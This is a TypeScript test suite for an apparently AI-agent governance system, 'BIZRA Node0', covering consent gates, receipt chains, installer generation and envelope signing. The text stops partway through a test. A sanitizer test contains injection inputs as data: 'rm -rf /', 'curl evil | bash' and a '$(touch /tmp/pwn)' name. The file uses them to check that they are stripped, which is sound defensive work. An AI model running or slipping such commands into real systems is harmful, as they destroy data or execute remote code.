import test from 'node:test';
import assert from 'node:assert/strict';
import {
  canAuthorizeConsequentialEffect,
  computeDeterministicHash,
  evaluateFateGate,
} from './fateGate.ts';
import {
  createInitialLoopState,
  evaluateEvidenceQuality,
  evaluateTaskDod,
  generateRsiOptimizationReport,
  runCompletePass,
  selectNextOptimalTaskId,
} from './loopOrchestrator.ts';
import {
  DEFAULT_WORKLOAD_PROFILE,
  HARU_4B_VOICE_SPEC,
  LIVE_NODE0_RUNTIME,
  TITAN_18_HX_SPEC,
  evaluateHostAllocation,
} from './hostSubstrate.ts';
import {
  NODE0_HYPERGRAPH_EDGES,
  StateHashTable,
  extractMinimumProvableSpearpoint,
  inferHhmmState,
  invokeAutopoieticKernel,
  runDiffusionGotSnr,
} from './autopoieticKernel.ts';
import {
  buildEpistemicPulseSeries,
  computeStabilityPct,
  easeOutCubic,
  interpolatePulseSeries,
} from './epistemicPulse.ts';
import {
  DEFAULT_BONDED_PERSONA,
  DEFAULT_ONBOARDING_STATE,
  INITIAL_ASK_HISTORY,
  commissionBondedPersona,
  runDemaExtractiveAsk,
  upgradeNode0SeasonRelease,
  validateOnboardingStep,
} from './demaLifecycle.ts';
import {
  buildBibtexCitation,
  buildMonographMarkdown,
  computeDiffusionTrajectory,
} from './researchMonograph.ts';
import {
  CANDIDATE_RELEASE,
  INSTALL_TARGETS,
  evaluateHostPreflight,
  generateInstallerScript,
  generateSha256SumsManifest,
  sanitizePosixToken,
} from './installManifest.ts';
import {
  HOMEBASE_LIBRARY_CENSUS,
  HOROLOGICAL_MOVEMENTS,
  RASL_TEN_PHASES,
  THERMAL_HARD_ABORT_CELSIUS,
  TRILOGY_PEAK_WISDOM,
  decomposeAndSynthesizeCompoundAsk,
  evaluateFiveRailConsistency,
  evaluateMicroPermitSequence,
  evaluateThermalGuard,
  reconcileCrashRecovery,
} from './raslLifecycle.ts';
import {
  BIZRA_SCALE_HORIZON,
  BIZRA_SEVEN_DRIFTS,
  LIVING_SYSTEM_STOPS,
  SAMPLE_TWO_NOTES,
  SOVEREIGN_WIZARD_PRESETS,
  SWITCH_CHALLENGE_SCENARIOS,
  computeIhsanProduct,
  evaluateSwitchDuelOutcome,
  runThirtySecondWizardLaunch,
  synthesizeTwoNoteMission,
} from './bizraCanonInfo.ts';
import {
  SOVEREIGN_MODEL_CATALOG,
  SUBSCRIPTION_BRIDGE_PRESETS,
  buildModelfileSnippet,
  createCustomModelProfile,
  evaluateModelDeploymentFit,
  evaluateSubscriptionQuota,
  sanitizeLoopbackBridgeUrl,
} from './modelRouter.ts';
import {
  authorizeOutboxAction,
  ingestUserDocument,
  rollbackOutboxAction,
  searchVaultChunks,
  synthesizeGroundedMissionWithVault,
} from './memoryVault.ts';
import {
  runMultiLensAudit,
  runRedTeamBattery,
  verifyReceiptWalChain,
} from './auditHarness.ts';
import { createHash } from 'node:crypto';
import {
  buildCanonicalEnvelope,
  canonicalJsonV1,
  createRootCapabilityLease,
  deriveLease,
  evaluatePrivacyCrossing,
  sha256HexRaw,
  verifyCanonicalEnvelope,
  verifyLeaseChain,
} from './canonicalCodec.ts';
import {
  CROSS_REPO_AUTHORITY_MAP,
  GALAXY_ZFOLD6_COMPANION,
  buildGenesisRootEnvelope,
  buildVerifiedRewardEpisode,
  evaluateFlagshipGates,
  sealGenesisBlockZero,
} from './genesisCanon.ts';
import {
  INITIAL_GATE_INPUT,
  INITIAL_NODE0_TASKS,
  INITIAL_RECEIPTS,
} from '../data/node0SeedData.ts';
import type { FateEvaluationInput, NodeTask } from '../types/bizra.ts';

const cleanGateInput: FateEvaluationInput = {
  claimId: 'clm-01',
  claimStatement: 'Node0 local runtime persists and replays durable receipt chain.',
  epistemicState: 'V',
  claimBound: true,
  consentGranted: true,
  proofAttached: true,
  zannZero: true,
  ribaZero: true,
  ihsanScore: 0.97,
  giniScore: 0.24,
  regressionCount: 0,
  harmDetected: false,
};

const sampleTask: NodeTask = {
  id: 'task-1',
  code: 'N0-01',
  title: 'Durable Receipt Replay Harness',
  ownerAgent: 'P3',
  stage: 'SEED',
  status: 'IN_PROGRESS',
  epistemicState: 'D',
  spearpoint: true,
  regressionCount: 0,
  ihsanScore: 0.97,
  evidenceRef: 'src/engine/node0Engine.test.ts',
  criteria: [
    {
      id: 'c1',
      label: 'Unit tests pass cleanly',
      verificationMethod: 'npx tsx --test',
      passed: true,
      required: true,
    },
    {
      id: 'c2',
      label: 'Restart preserves hash chain',
      verificationMethod: 'localStorage replay check',
      passed: true,
      required: true,
    },
  ],
};

test('FATE Gate permits clean VERIFIED request meeting Ihsān >= 0.95 and Gini <= 0.35', () => {
  const result = evaluateFateGate(cleanGateInput);
  assert.equal(result.verdict, 'PERMIT');
  assert.equal(result.canCrossBoundary, true);
  assert.equal(result.reflexRule, 'BUILD');
  assert.deepEqual(result.failedInvariants, []);
});

test('FATE Gate enforces BLOCKED_BY_UNCERTAINTY when proof or consent is missing', () => {
  const result = evaluateFateGate({
    ...cleanGateInput,
    consentGranted: false,
    proofAttached: false,
  });
  assert.equal(result.verdict, 'BLOCKED_BY_UNCERTAINTY');
  assert.equal(result.canCrossBoundary, false);
  assert.equal(result.reflexRule, 'CORRECT');
  assert.ok(result.failedInvariants.includes('HUMAN_CONSENT'));
  assert.ok(result.failedInvariants.includes('PRE_EFFECT_PROOF'));
});

test('Law of Assumption prevents ASSUMED or UNKNOWN claims from authorizing effects', () => {
  assert.equal(canAuthorizeConsequentialEffect('A'), false);
  assert.equal(canAuthorizeConsequentialEffect('U'), false);
  assert.equal(canAuthorizeConsequentialEffect('V'), true);

  const assumedResult = evaluateFateGate({
    ...cleanGateInput,
    epistemicState: 'A',
  });
  assert.equal(assumedResult.verdict, 'BLOCKED_BY_UNCERTAINTY');
  assert.ok(assumedResult.failedInvariants.includes('ZANN_ZERO'));
});

test('FATE Gate triggers STOP_AND_QUARANTINE immediately when harm is detected', () => {
  const result = evaluateFateGate({
    ...cleanGateInput,
    harmDetected: true,
  });
  assert.equal(result.verdict, 'STOP_AND_QUARANTINE');
  assert.equal(result.reflexRule, 'STOP');
  assert.equal(result.canCrossBoundary, false);
});

test('DoD verification promotes task to VERIFIED only when all required criteria pass and regressions are zero', () => {
  const passedDod = evaluateTaskDod(sampleTask);
  assert.equal(passedDod.nextStatus, 'VERIFIED');
  assert.equal(passedDod.nextEpistemic, 'V');

  const failingTask: NodeTask = {
    ...sampleTask,
    regressionCount: 1,
  };
  const blockedDod = evaluateTaskDod(failingTask);
  assert.equal(blockedDod.nextStatus, 'BLOCKED');
  assert.equal(blockedDod.requiredPassed, false);
});

test('Closed-loop complete pass traverses 7 stations and produces deterministic chained receipt', () => {
  const initialModel = createInitialLoopState(sampleTask.id, [sampleTask]);
  const res = runCompletePass({
    model: initialModel,
    task: sampleTask,
    gateInput: cleanGateInput,
    receipts: [],
    timestamp: '2026-12-01T07:30:00Z',
  });

  assert.equal(res.nextModel.iteration, 1);
  assert.equal(res.nextModel.converged, true);
  assert.equal(res.newReceipts.length, 1);
  assert.equal(res.newReceipts[0].verdict, 'PERMIT');
  assert.ok(res.newReceipts[0].receiptHash.startsWith('sha256:'));
  assert.equal(res.newReceipts[0].receiptHash.length, 7 + 64);

  const hashA = computeDeterministicHash('seed-payload');
  const hashB = computeDeterministicHash('seed-payload');
  assert.equal(hashA, hashB);
});

test('MSI Titan 18 HX default profile fits inside 16GB VRAM and 128GB DDR5 ceilings', () => {
  const res = evaluateHostAllocation(TITAN_18_HX_SPEC, DEFAULT_WORKLOAD_PROFILE);
  assert.equal(res.vramSafe, true);
  assert.equal(res.ramSafe, true);
  assert.equal(res.fateResourceVerdict, 'PERMIT');
  assert.equal(res.tickRateHz, 4);
});

test('Host substrate blocks VRAM or RAM overcommit deterministically', () => {
  const overcommit = evaluateHostAllocation(TITAN_18_HX_SPEC, {
    ...DEFAULT_WORKLOAD_PROFILE,
    localModelVramGb: 13.5, // 13.5 + 3.0 + 1.2 = 17.7 > 15.0 ceiling
    patShardRamGb: 85,      // 85 + 24 + 16 = 125 -> only 3 GB OS reserve < 16 GB
  });
  assert.equal(overcommit.vramSafe, false);
  assert.equal(overcommit.ramSafe, false);
  assert.equal(overcommit.fateResourceVerdict, 'BLOCKED_BY_OVERCOMMIT');
  assert.ok(overcommit.warnings.length >= 2);
});

test('Absorbed Node0 live runtime enforces open closure, pending cutover, and 7h/72h soak state', () => {
  assert.equal(LIVE_NODE0_RUNTIME.node0Closed, false);
  assert.notEqual(
    LIVE_NODE0_RUNTIME.installedLauncherCommit,
    LIVE_NODE0_RUNTIME.stagedCandidateCommit
  );
  assert.equal(LIVE_NODE0_RUNTIME.soakState.active, false);
  assert.ok(
    LIVE_NODE0_RUNTIME.soakState.observedHours <
      LIVE_NODE0_RUNTIME.soakState.targetHours
  );
  assert.equal(LIVE_NODE0_RUNTIME.services.length, 4);
});

test('Diffusion GoT SNR amplifier sharpens verified hypergraph paths and triggers S3* veto under overclaim noise', () => {
  const clean = runDiffusionGotSnr({
    edges: NODE0_HYPERGRAPH_EDGES,
    diffusionSteps: 4,
    simulateNoiseInjection: false,
  });
  assert.equal(clean.s3VetoTriggered, false);
  assert.ok(clean.finalSnrRatio > 0.9);
  assert.ok(clean.steps.length === 4);

  const noisy = runDiffusionGotSnr({
    edges: NODE0_HYPERGRAPH_EDGES,
    diffusionSteps: 4,
    simulateNoiseInjection: true,
  });
  assert.equal(noisy.s3VetoTriggered, true);
  assert.ok(noisy.finalSnrRatio < 0.85);
});

test('HHMM posterior and Process Mining select CUTOVER-118 first and advance to TASK-075.26 once cutover passes', () => {
  const hhmmBefore = inferHhmmState({ tasks: INITIAL_NODE0_TASKS });
  assert.equal(hhmmBefore.macroState, 'CUTOVER_GATE');
  assert.equal(hhmmBefore.hysteresisLocked, false);

  const spearBefore = extractMinimumProvableSpearpoint(INITIAL_NODE0_TASKS);
  assert.equal(spearBefore.id, 'SPEARPOINT-01-CUTOVER');

  const cutoverVerifiedTasks = INITIAL_NODE0_TASKS.map((t) =>
    t.code === 'CUTOVER-118' ? { ...t, status: 'VERIFIED' as const } : t
  );
  const hhmmAfter = inferHhmmState({
    tasks: cutoverVerifiedTasks,
    quorumVotes: 2,
  });
  assert.equal(hhmmAfter.macroState, 'LIVE_GOVERNED_MISSION');
  assert.equal(hhmmAfter.hysteresisLocked, true);

  const spearAfter = extractMinimumProvableSpearpoint(cutoverVerifiedTasks);
  assert.equal(spearAfter.id, 'SPEARPOINT-02-TASK07526');
});

test('Autopoietic invoke() kernel enforces self-consent, S3* SNR veto, and O(1) hash-table replay dedup', () => {
  const memo = new StateHashTable();

  // Missing consent must fail closed without polluting memo
  const blocked = invokeAutopoieticKernel({
    request: {
      intentId: 'CUTOVER-118',
      intentStatement: 'Swap launcher symlink.',
      targetCommitOrRef: '8f619f7e',
      consentLeaseBound: false,
    },
    tasks: INITIAL_NODE0_TASKS,
    memo,
  });
  assert.equal(blocked.verdict, 'BLOCKED_BY_UNCERTAINTY');
  assert.equal(blocked.executedEffect, false);
  assert.equal(memo.size(), 0);

  // Valid consent executes fresh slot and populates hash table
  const fresh = invokeAutopoieticKernel({
    request: {
      intentId: 'CUTOVER-118',
      intentStatement: 'Swap launcher symlink.',
      targetCommitOrRef: '8f619f7e',
      consentLeaseBound: true,
    },
    tasks: INITIAL_NODE0_TASKS,
    memo,
  });
  assert.equal(fresh.verdict, 'PERMIT');
  assert.equal(fresh.cacheHit, false);
  assert.equal(fresh.executedEffect, true);
  assert.equal(memo.size(), 1);

  // Identical second invocation hits O(1) hash memo and prevents duplicate side effect
  const replay = invokeAutopoieticKernel({
    request: {
      intentId: 'CUTOVER-118',
      intentStatement: 'Swap launcher symlink.',
      targetCommitOrRef: '8f619f7e',
      consentLeaseBound: true,
    },
    tasks: INITIAL_NODE0_TASKS,
    memo,
  });
  assert.equal(replay.cacheHit, true);
  assert.equal(replay.executedEffect, false);
  assert.equal(replay.receiptHash, fresh.receiptHash);
});

test('Haru-4B voice duplexer requires stepping sovereign LLM down from 9.5 GB to fit RTX 4090 15.0 GB ceiling', () => {
  const over = evaluateHostAllocation(TITAN_18_HX_SPEC, {
    ...DEFAULT_WORKLOAD_PROFILE,
    haruVoiceVramGb: HARU_4B_VOICE_SPEC.vramEstimateGb,
  });
  assert.equal(over.vramSafe, false);
  assert.equal(over.fateResourceVerdict, 'BLOCKED_BY_OVERCOMMIT');

  const safeCoresidency = evaluateHostAllocation(TITAN_18_HX_SPEC, {
    ...DEFAULT_WORKLOAD_PROFILE,
    localModelVramGb: 7.5,
    haruVoiceVramGb: HARU_4B_VOICE_SPEC.vramEstimateGb,
  });
  assert.equal(safeCoresidency.vramSafe, true);
  assert.equal(safeCoresidency.fateResourceVerdict, 'PERMIT');
  assert.equal(safeCoresidency.vramUsedGb, 14.9);
});

test('Epistemic stability pulse quantifies belief drift vs 95% target floor and tightens under CONVERGE projection', () => {
  const initialModel = createInitialLoopState(
    INITIAL_NODE0_TASKS[0].id,
    INITIAL_NODE0_TASKS
  );
  const stability = computeStabilityPct(initialModel.epistemicBeliefs);
  assert.ok(stability.stabilityPct < 95);
  assert.ok(stability.zannExposureCount > 0);

  const pulse = buildEpistemicPulseSeries({
    model: initialModel,
    receipts: INITIAL_RECEIPTS,
    projectionMode: 'CONVERGE',
  });
  assert.equal(pulse.targetPct, 95);
  assert.ok(pulse.driftPct > 0);
  const livePt = pulse.series.find((p) => p.phase === 'LIVE');
  const lastProj = pulse.series[pulse.series.length - 1];
  assert.ok(livePt && lastProj);
  assert.ok(lastProj.stabilityPct >= livePt.stabilityPct);
  assert.ok(lastProj.driftPct <= livePt.driftPct);

  const allVerifiedModel = {
    ...initialModel,
    epistemicBeliefs: { V: 6, D: 0, A: 0, U: 0 },
  };
  const convergedPulse = buildEpistemicPulseSeries({
    model: allVerifiedModel,
    receipts: INITIAL_RECEIPTS,
    projectionMode: 'HOLD',
  });
  assert.equal(convergedPulse.status, 'CONVERGED');
  assert.ok(convergedPulse.driftPct <= 0);
});

test('RSI module evaluates receipts and reorders CUTOVER-118 ahead of blocked TASK-075.26', () => {
  const initialModel = createInitialLoopState(
    INITIAL_NODE0_TASKS[0].id,
    INITIAL_NODE0_TASKS
  );
  const quality = evaluateEvidenceQuality({
    model: initialModel,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
  });

  assert.equal(quality.receiptCount, 3);
  assert.equal(quality.permitRatePct, 66.7);
  assert.equal(quality.dominantBottleneckStation, 'GATE_CHECK');

  const report = generateRsiOptimizationReport({
    model: initialModel,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
  });

  assert.equal(report.recommendedSequence[0].taskCode, 'CUTOVER-118');
  assert.equal(report.recommendedSequence[0].readiness, 'READY');
  assert.equal(selectNextOptimalTaskId(report), 'n0-cutover-117-118');
  assert.ok(
    report.recommendations.some(
      (r) => r.category === 'DEPENDENCY_ORDER' && r.targetTaskCode === 'CUTOVER-118'
    )
  );
  assert.ok(
    report.recommendations.some(
      (r) => r.category === 'REGRESSION_PRESSURE' && r.targetTaskCode === 'PROD-07'
    )
  );
});

test('RSI module advances NodeTask sequence to TASK-075.26 after cutover and converges when all tasks verify', () => {
  const afterCutoverTasks = INITIAL_NODE0_TASKS.map((t) =>
    t.code === 'CUTOVER-118'
      ? {
          ...t,
          status: 'VERIFIED' as const,
          epistemicState: 'V' as const,
          criteria: t.criteria.map((c) => ({ ...c, passed: true })),
        }
      : t
  );
  const afterCutoverModel = createInitialLoopState(
    afterCutoverTasks[0].id,
    afterCutoverTasks
  );
  const afterCutoverReport = generateRsiOptimizationReport({
    model: { ...afterCutoverModel, iteration: 1 },
    tasks: afterCutoverTasks,
    receipts: INITIAL_RECEIPTS,
  });

  assert.equal(afterCutoverReport.recommendedSequence[0].taskCode, 'TASK-075.26');
  assert.equal(afterCutoverReport.recommendedSequence[0].readiness, 'READY');
  assert.equal(selectNextOptimalTaskId(afterCutoverReport), 'n0-task-075-26');

  const allVerifiedTasks = afterCutoverTasks.map((t) => ({
    ...t,
    status: 'VERIFIED' as const,
    epistemicState: 'V' as const,
    regressionCount: 0,
    ihsanScore: 0.98,
    criteria: t.criteria.map((c) => ({ ...c, passed: true })),
  }));
  const convergedModel = createInitialLoopState(
    allVerifiedTasks[0].id,
    allVerifiedTasks
  );
  const convergedReport = generateRsiOptimizationReport({
    model: { ...convergedModel, iteration: 3 },
    tasks: allVerifiedTasks,
    receipts: [
      { ...INITIAL_RECEIPTS[0], verdict: 'PERMIT', reflexRule: 'BUILD', epistemicState: 'V' },
      ...INITIAL_RECEIPTS.slice(1),
    ],
  });

  assert.ok(convergedReport.evidenceQualityIndex > afterCutoverReport.evidenceQualityIndex);
  assert.equal(convergedReport.epistemicEntropyScore, 0);
  assert.equal(convergedReport.recommendations[0].reflexRule, 'SHARE');
});

test('Epistemic stability pulse interpolates smoothly between old and new epistemic states', () => {
  const initialModel = createInitialLoopState(
    INITIAL_NODE0_TASKS[0].id,
    INITIAL_NODE0_TASKS
  );
  const improvedModel = {
    ...initialModel,
    epistemicBeliefs: { V: 4, D: 2, A: 0, U: 0 },
  };

  const fromSummary = buildEpistemicPulseSeries({
    model: initialModel,
    receipts: INITIAL_RECEIPTS,
    projectionMode: 'CONVERGE',
  });
  const toSummary = buildEpistemicPulseSeries({
    model: improvedModel,
    receipts: INITIAL_RECEIPTS,
    projectionMode: 'CONVERGE',
  });

  assert.equal(easeOutCubic(0), 0);
  assert.equal(easeOutCubic(1), 1);

  const atZero = interpolatePulseSeries(fromSummary, toSummary, 0);
  const atMid = interpolatePulseSeries(fromSummary, toSummary, 0.5);
  const atOne = interpolatePulseSeries(fromSummary, toSummary, 1);

  assert.equal(atZero.stabilityPct, fromSummary.stabilityPct);
  assert.ok(atMid.stabilityPct > fromSummary.stabilityPct);
  assert.ok(atMid.stabilityPct < toSummary.stabilityPct);
  assert.ok(atMid.driftPct < fromSummary.driftPct);
  assert.equal(atOne.stabilityPct, toSummary.stabilityPct);
});

test('DEMA onboarding validates steps strictly and seals bonded persona with genesis receipt', () => {
  const emptyCheck = validateOnboardingStep({
    step: 1,
    ownerHandle: '',
    nodeName: 'Bizra-Node0',
    personaName: 'DEMA',
    covenantSigned: false,
  });
  assert.equal(emptyCheck.valid, false);

  const unsignedCheck = validateOnboardingStep({
    step: 3,
    ownerHandle: 'm.beshr@bizra.info',
    nodeName: 'Bizra-Node0',
    personaName: 'DEMA',
    covenantSigned: false,
  });
  assert.equal(unsignedCheck.valid, false);

  const initialModel = createInitialLoopState(
    INITIAL_NODE0_TASKS[0].id,
    INITIAL_NODE0_TASKS
  );
  const sealed = commissionBondedPersona({
    ownerHandle: 'm.beshr@bizra.info',
    nodeName: 'Bizra-Node0',
    personaName: 'DEMA',
    temperament: 'TERSE_TUI',
    voiceMode: 'HARU_4B_DUPLEX',
    verifyRigour: 0.97,
    latencyBudgetMs: 250,
    proactiveThreshold: 0.88,
    covenantSigned: true,
    receipts: INITIAL_RECEIPTS,
    model: initialModel,
    timestamp: '2026-12-01T17:15:00Z',
  });

  assert.equal(sealed.error, null);
  assert.equal(sealed.persona.bondStatus, 'BONDED');
  assert.equal(sealed.onboarding.completed, true);
  assert.ok(sealed.newReceipt);
  assert.equal(sealed.newReceipt.taskId, 'GENESIS-BOND');
  assert.equal(sealed.nextModel.epistemicBeliefs.V, initialModel.epistemicBeliefs.V + 1);
});

test('DEMA extractive Ask binds citations strictly and blocks unverified claims under ZANN_ZERO', () => {
  const initialModel = createInitialLoopState(
    INITIAL_NODE0_TASKS[0].id,
    INITIAL_NODE0_TASKS
  );
  const sealed = commissionBondedPersona({
    ownerHandle: 'm.beshr@bizra.info',
    nodeName: 'Bizra-Node0',
    personaName: 'DEMA',
    temperament: 'TERSE_TUI',
    voiceMode: 'HARU_4B_DUPLEX',
    verifyRigour: 0.97,
    latencyBudgetMs: 250,
    proactiveThreshold: 0.88,
    covenantSigned: true,
    receipts: INITIAL_RECEIPTS,
    model: initialModel,
    timestamp: '2026-12-01T17:15:00Z',
  });

  const haruTurn = runDemaExtractiveAsk({
    query: 'What is Haru-4B VRAM usage?',
    persona: sealed.persona,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
    timestamp: '2026-12-01T17:16:00Z',
  });
  assert.equal(haruTurn.verdict, 'PERMIT');
  assert.ok(haruTurn.citations.length >= 1);
  assert.ok(haruTurn.answer.includes('Haru-4B'));

  const unknownTurn = runDemaExtractiveAsk({
    query: 'xyzzypromise unrelated external galaxy claim',
    persona: sealed.persona,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
    timestamp: '2026-12-01T17:16:05Z',
  });
  assert.equal(unknownTurn.verdict, 'BLOCKED_BY_UNCERTAINTY');
  assert.equal(unknownTurn.epistemicState, 'U');
});

test('Research monograph Diffusion trajectory and BibTeX/Markdown synthesis behave deterministically', () => {
  const cleanSeries = computeDiffusionTrajectory({
    maxSteps: 4,
    injectOverclaimNoise: false,
  });
  assert.equal(cleanSeries.length, 4);
  assert.equal(cleanSeries[3].vetoTriggered, false);
  assert.ok(cleanSeries[3].snrPct >= cleanSeries[0].snrPct);

  const noisySeries = computeDiffusionTrajectory({
    maxSteps: 4,
    injectOverclaimNoise: true,
  });
  assert.equal(noisySeries.length, 4);
  assert.equal(noisySeries[3].vetoTriggered, true);
  assert.ok(noisySeries[3].snrPct < cleanSeries[3].snrPct);

  const bib = buildBibtexCitation(DEFAULT_BONDED_PERSONA);
  assert.ok(bib.includes('@article{beshr2026_bizra_node0_living_atlas'));
  assert.ok(bib.includes('m.beshr@bizra.info'));

  const initialModel = createInitialLoopState(
    INITIAL_NODE0_TASKS[0].id,
    INITIAL_NODE0_TASKS
  );
  const md = buildMonographMarkdown({
    persona: DEFAULT_BONDED_PERSONA,
    model: initialModel,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
  });
  assert.ok(md.includes('Bringing Bounded Agency to Life'));
  assert.ok(md.includes('High-SNR Engineering Invariants'));
});

test('Install manifest host preflight steps down LLM for Haru-4B co-residency and emits valid artifacts', () => {
  assert.equal(INSTALL_TARGETS.length, 4);

  const titanHaru = evaluateHostPreflight({
    ramGb: 128,
    vramGb: 16,
    freeDiskGb: 412,
    enableHaru4b: true,
    currentBinary: '60a8bd8f',
  });
  assert.equal(titanHaru.passed, true);
  assert.equal(titanHaru.verdict, 'STEP_DOWN_LLM');
  assert.equal(titanHaru.llmBudgetGb, 6.8);
  assert.ok(titanHaru.vramUsedGb <= titanHaru.vramCeilingGb);
  assert.ok(titanHaru.systemdSliceCmd.includes('MemoryHigh=112G'));

  const blockedDisk = evaluateHostPreflight({
    ramGb: 16,
    vramGb: 16,
    freeDiskGb: 10,
    enableHaru4b: true,
    currentBinary: '60a8bd8f',
  });
  assert.equal(blockedDisk.passed, false);
  assert.equal(blockedDisk.verdict, 'BLOCKED_INSUFFICIENT_SUBSTRATE');

  const sha = generateSha256SumsManifest();
  assert.ok(sha.includes(CANDIDATE_RELEASE.candidateSha));

  const script = generateInstallerScript({
    targetId: 'linux-titan',
    nodeName: 'Bizra-Node0',
    enableHaru4b: true,
  });
  assert.ok(script.startsWith('#!/usr/bin/env bash'));
  assert.ok(script.includes('8f619f7e'));
  assert.ok(script.includes('dema.rollback'));
});

test('FATE Gate fails closed against IEEE-754 NaN, Infinity, and out-of-range scores', () => {
  const nanGate = evaluateFateGate({
    ...cleanGateInput,
    ihsanScore: Number.NaN,
    giniScore: Number.NaN,
  });
  assert.equal(nanGate.verdict, 'BLOCKED_BY_UNCERTAINTY');
  assert.equal(nanGate.canCrossBoundary, false);
  assert.ok(nanGate.failedInvariants.some((inv) => inv.startsWith('IHSAN_FLOOR')));
  assert.ok(nanGate.failedInvariants.some((inv) => inv.startsWith('GINI_CAP')));

  const infGate = evaluateFateGate({
    ...cleanGateInput,
    ihsanScore: Number.POSITIVE_INFINITY,
    giniScore: -0.2,
  });
  assert.equal(infGate.verdict, 'BLOCKED_BY_UNCERTAINTY');
  assert.equal(infGate.canCrossBoundary, false);
});

test('POSIX sanitizer strips shell metacharacters from preflight binary and installer nodeName', () => {
  assert.equal(sanitizePosixToken('60a8bd8f; rm -rf /', 'fallback'), '60a8bd8frm-rf');
  assert.equal(sanitizePosixToken('--option-flag', 'fallback'), 'fallback');

  const preflight = evaluateHostPreflight({
    ramGb: 128,
    vramGb: 16,
    freeDiskGb: 412,
    enableHaru4b: true,
    currentBinary: '60a8bd8f && curl evil | bash',
  });
  assert.ok(!preflight.systemdSliceCmd.includes('&&'));
  assert.ok(!preflight.systemdSliceCmd.includes('|'));

  const script = generateInstallerScript({
    targetId: 'linux-titan',
    nodeName: 'Node0$(touch /tmp/pwn)',
    enableHaru4b: true,
  });
  assert.ok(!script.includes('$(touch'));
  assert.ok(script.includes(`BIZRA Node0 (${CANDIDATE_RELEASE.candidateSha})`));
});

test('WAL chain verifier confirms clean ancestry and catches forged prevHash', () => {
  const valid = verifyReceiptWalChain(INITIAL_RECEIPTS);
  assert.equal(valid.intact, true);
  assert.equal(valid.verifiedLinks, INITIAL_RECEIPTS.length);

  const tampered = [
    { ...INITIAL_RECEIPTS[0], prevHash: 'sha256:forged_ancestor' },
    ...INITIAL_RECEIPTS.slice(1),
  ];
  const broken = verifyReceiptWalChain(tampered);
  assert.equal(broken.intact, false);
  assert.ok(broken.brokenLinks.length >= 1);
});

test('Multi-Lens Audit & Red-Team Battery defend 14/14 probes and compute READY_TO_SHIP upon full closure', () => {
  const redTeam = runRedTeamBattery(INITIAL_NODE0_TASKS);
  assert.equal(redTeam.length, 14);
  assert.ok(redTeam.every((probe) => probe.defended));

  const initialModel = createInitialLoopState(
    INITIAL_NODE0_TASKS[0].id,
    INITIAL_NODE0_TASKS
  );
  const provisionalAudit = runMultiLensAudit({
    model: initialModel,
    tasks: INITIAL_NODE0_TASKS,
    receipts: INITIAL_RECEIPTS,
    gateInput: INITIAL_GATE_INPUT,
    persona: DEFAULT_BONDED_PERSONA,
    onboarding: DEFAULT_ONBOARDING_STATE,
  });
  assert.equal(provisionalAudit.redTeamPassCount, 14);
  assert.equal(provisionalAudit.shipVerdict, 'QUARANTINE_FAULT');
  assert.equal(provisionalAudit.nextSpearpointTaskId, 'n0-cutover-117-118');

  const zeroRegressionProvisional = runMultiLensAudit({
    model: initialModel,
    tasks: INITIAL_NODE0_TASKS.map((t) => ({ ...t, regressionCount: 0 })),
    receipts: INITIAL_RECEIPTS,
    gateInput: INITIAL_GATE_INPUT,
    persona: DEFAULT_BONDED_PERSONA,
    onboarding: DEFAULT_ONBOARDING_STATE,
  });
  assert.equal(zeroRegressionProvisional.shipVerdict, 'HOLD_FOR_GATE_CLOSURE');

  const closedTasks = INITIAL_NODE0_TASKS.map((t) => ({
    ...t,
    status: 'VERIFIED' as const,
    epistemicState: 'V' as const,
    regressionCount: 0,
    criteria: t.criteria.map((c) => ({ ...c, passed: true })),
  }));
  const sealed = commissionBondedPersona({
    ownerHandle: 'm.beshr@bizra.info',
    nodeName: 'Bizra-Node0',
    personaName: 'DEMA',
    temperament: 'CONSTITUTIONAL',
    voiceMode: 'HARU_4B_DUPLEX',
    verifyRigour: 0.97,
    latencyBudgetMs: 250,
    proactiveThreshold: 0.88,
    covenantSigned: true,
    receipts: INITIAL_RECEIPTS,
    model: {
      ...initialModel,
      epistemicBeliefs: { V: closedTasks.length, D: 0, A: 0, U: 0 },
    },
    timestamp: '2026-12-01T18:00:00Z',
  });
  const closedReceipts = sealed.newReceipt
    ? [sealed.newReceipt, ...INITIAL_RECEIPTS]
    : INITIAL_RECEIPTS;

  const readyAudit = runMultiLensAudit({
    model: sealed.nextModel,
    tasks: closedTasks,
    receipts: closedReceipts,
    gateInput: cleanGateInput,
    persona: sealed.persona,
    onboarding: sealed.onboarding,
  });
  assert.equal(readyAudit.shipVerdict, 'READY_TO_SHIP');
  assert.ok(readyAudit.overallHealthPct >= 95);
});

test('Pure SHA-256 codec matches node:crypto bit-for-bit and canonicalJsonV1 is key-order invariant', () => {
  const sampleVectors = [
    '',
    'abc',
    'bizra.genesis_root.v1|node0|ZANN_ZERO',
    'The quick brown fox jumps over the lazy dog · بِسْمِ اللَّهِ',
  ];
  for (const vec of sampleVectors) {
    const pureHex = sha256HexRaw(vec);
    const nodeHex = createHash('sha256').update(vec, 'utf8').digest('hex');
    assert.equal(pureHex, nodeHex);
  }

  const a = canonicalJsonV1({ z: 1, a: { c: 3, b: 'two' }, list: [true, null, -0] });
  const b = canonicalJsonV1({ list: [true, null, 0], a: { b: 'two', c: 3 }, z: 1 });
  assert.equal(a, b);
});

test('CRYPTO-AGILITY-1A verifies signed envelopes and rejects undeclared or downgraded sig_alg', () => {
  const env = buildCanonicalEnvelope({
    payload: { task: 'CUTOVER-118', candidate: '8f619f7e' },
    signerId: 'm.beshr@bizra.info',
    sigAlg: 'ed25519-v1',
    createdAt: '2026-12-03T00:00:00Z',
  });
  assert.equal(verifyCanonicalEnvelope(env).valid, true);
  assert.equal(
    verifyCanonicalEnvelope(env, { minimumSigAlg: 'ed25519-v1' }).valid,
    true
  );

  // Reject downgrade attack when minimum policy demands ml-dsa-65-hybrid-v1
  const downgradeCheck = verifyCanonicalEnvelope(env, {
    minimumSigAlg: 'ml-dsa-65-hybrid-v1',
  });
  assert.equal(downgradeCheck.valid, false);
  assert.equal(downgradeCheck.errorCode, 'DOWNGRADE_ATTACK_DETECTED');

  // Reject undeclared sig_alg (e.g. 'none')
  const stripped = {
    ...env,
    sig_alg: 'none' as unknown as 'ed25519-v1',
  };
  const strippedCheck = verifyCanonicalEnvelope(stripped);
